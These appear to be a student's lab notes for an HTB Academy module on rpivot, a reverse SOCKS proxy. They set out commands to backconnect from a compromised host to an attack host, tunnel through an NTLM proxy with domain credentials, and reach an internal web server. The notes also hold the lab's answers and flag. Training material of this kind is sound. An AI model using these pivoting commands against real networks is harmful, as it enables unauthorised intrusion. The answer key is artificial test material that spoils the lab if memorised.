Web Server Pivoting with Rpivot

HTB Academy CPTS path, module notes for Ebenezer (Pivoting, Tunneling, and Port Forwarding)

What Rpivot Is

Rpivot is a reverse SOCKS proxy tool written in Python2, used for SOCKS tunneling.

It binds a machine inside a corporate network back out to an external server, exposing the client's local access on the server side.
Useful when you need to pivot into an internal network from outside, especially where the internal host can't accept inbound connections but can make outbound ones.
Scenario

An internal web server sits at 172.16.5.135 (inside the 172.16.5.0/23 network). The goal is to reach it from the attack host using rpivot as the pivot mechanism.

1. Clone Rpivot
git clone https://github.com/klsecservices/rpivot.git
2. Start the Server Side (on the Attack Host)
python2 server.py --proxy-port 9050 --server-port 9999 --server-ip 0.0.0.0
--server-port 9999 — the port the client (on the pivot target) will connect back to.
--proxy-port 9050 — the local SOCKS proxy port that proxychains will use.
--server-ip 0.0.0.0 — listen on all interfaces.
3. Transfer Rpivot to the Target
scp -r rpivot ubuntu@<IpaddressOfTarget>:/home/ubuntu/
4. Start the Client Side (on the Pivot Target)
python2 client.py --server-ip 10.10.14.18 --server-port 9999
Connects back ("backconnects") from the compromised Ubuntu server to the attack host on port 9999.
A successful connection shows up on the server side as e.g. New connection from host 10.129.202.64, source port 35226.
5. Route Traffic Through Proxychains

With the rpivot SOCKS proxy listening on 127.0.0.1:9050 (set up by server.py in step 2), configure proxychains to use that port (same as earlier sections: edit /etc/proxychains.conf).

6. Access the Internal Web Server
proxychains firefox-esr 172.16.5.135:80

Browses to the internal web server through the full rpivot + proxychains chain.

Bonus: Pivoting Through an NTLM-Authenticated HTTP Proxy

Some organizations front their Domain Controller with an HTTP proxy requiring NTLM authentication. When a direct pivot to the external attack host on the cloud isn't possible, rpivot's client.py supports authenticating through that NTLM proxy directly:

python client.py --server-ip <IPaddressofTargetWebServer> --server-port 8080 --ntlm-proxy-ip <IPaddressofProxy> --ntlm-proxy-port 8081 --domain <nameofWindowsDomain> --username <username> --password <password>
--ntlm-proxy-ip / --ntlm-proxy-port — the NTLM proxy's address and port.
--domain / --username / --password — credentials to authenticate through the NTLM proxy.
Quick Command Reference
Command	Purpose
git clone https://github.com/klsecservices/rpivot.git	Get rpivot
python2 server.py --proxy-port <port> --server-port <port> --server-ip 0.0.0.0	Start rpivot server on attack host
scp -r rpivot user@target:/path/	Transfer rpivot to the pivot target
python2 client.py --server-ip <attack_ip> --server-port <port>	Backconnect from the pivot target
proxychains firefox-esr <ip>:<port>	Browse an internal service through the tunnel
python client.py --server-ip <ip> --server-port <port> --ntlm-proxy-ip <ip> --ntlm-proxy-port <port> --domain <domain> --username <user> --password <pass>	Pivot through an NTLM-authenticated proxy
Key Takeaways
Rpivot is a reverse SOCKS proxy: the internal client connects out to the external server, which is the opposite direction from a standard SSH -D dynamic forward (where you connect in to the pivot).
It's Python2-based — note the python2 invocations.
Once the server/client connection is up, proxychains (pointed at the server's --proxy-port) is used exactly as with other SOCKS-based techniques.
The NTLM proxy option makes rpivot specifically useful in corporate environments where outbound traffic must pass through an authenticated HTTP proxy, which other techniques may not handle.
My Notes / To Work On

Question 1
From which host will rpivot's server.py need to be run from? The Pivot Host or Attack Host? Submit Pivot Host or Attack Host as the answer.
answer: Attack Host

Question 2
From which host will rpivot's client.py need to be run from? The Pivot Host or Attack Host. Submit Pivot Host or Attack Host as the answer.
answer: Pivot Host

Question 3
Using the concepts taught in this section, connect to the web server on the internal network. Submit the flag presented on the home page as the answer.
> git clone https://github.com/klsecservices/rpivot.git
> cd rpivot/
> docker run -it --rm \
  -v "$(pwd)":/rpivot \
  -p 9999:9999 -p 9050:9050 \
  --network host \
  python:2.7 bash

> cd /rpivot
> pip install -r requirements.txt 
> python server.py --proxy-port 9050 --server-port 9999 --server-ip 0.0.0.0

> scp -r rpivot ubuntu@10.129.246.43:/home/ubuntu/

on the pivot host
ubuntu@WEB01:~/rpivot$ python2 client.py --server-ip 10.10.17.56 --server-port 9999

>proxychains firefox 172.16.5.135:80
or
ubuntu@WEB01:~$ curl 172.16.5.135:80
Answer:  I_L0v3_Pr0xy_Ch@ins